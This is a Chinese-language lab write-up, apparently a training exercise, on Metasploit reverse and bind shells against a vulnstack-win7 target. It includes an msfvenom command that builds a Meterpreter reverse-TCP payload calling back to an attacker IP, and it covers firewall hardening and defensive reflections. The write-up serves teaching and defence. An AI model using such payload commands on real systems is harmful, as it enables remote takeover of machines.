---
title: text1
date: 2025-10-28 14:32:34
tags: [1]
---
## 任务1:下载并安装vulnstack-win7
## 任务2:使用MSE的msfvenom工具生成定制化的有效负载，并理解正向连接与反向连接的本质区别及适用场景任务3:目标机为vulnstack-win7，攻击机为kali
反向TCP Shell 目标机主动向攻击机发起连接
正向TCP Shell 攻击机主动连接目标机开放端口

生成反向 TCP Shell
windows/x64/meterpreter/reverse tcp生成正向 TCP Shell
windows/x64/meterpreter/bind tcp在攻击机上配置Metasploit的multi/handler模块，设置相应的载荷，并指定目标机RHOST和绑定的端口

反向
![反向](./images/msfvenom.jpg)
```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.116.131 LPORT=7777 -f exe -o payload.exe
```

## 任务3生成的正向反向she11，要求上线不成功
监听
```
msfconsole 
```
![监听](./images/msfconsole.jpg)
查找handle
```
search handle
```
选取合适编号使用(use)
![use](./images/use.jpg)
## 任务4:对目标windows主机进行安全加固创建一条新的入站规则，策略为阻止
创建一条新的出站规则，策略为阻止
验证
![](./images/1.png)
![](./images/2.png)
![](./images/3.png)
![](./images/4.png)
## 任务5:完成以下思考:
在真实的渗透测试中，什么场景下更适合使用反向 She11?什么场景下更适合使用正向 shel1?
反向：目标机在内网且可出网、攻击机无固定公网IP、目标机入站流量被防火墙严格限制。
正向：攻击机可直接访问目标机（如目标机暴露在公网）、目标机无出网权限。


仅通过配置出站规则，能否有效防御所有反向连接?为什么?
不能。攻击者可利用目标机允许出站的常用端口攻击
除了基于端口的防火墙规则，还有哪些更高级的加固手段可以防御此类攻击?
应用白名单
EDR（端点检测与响应）
网络流量分析

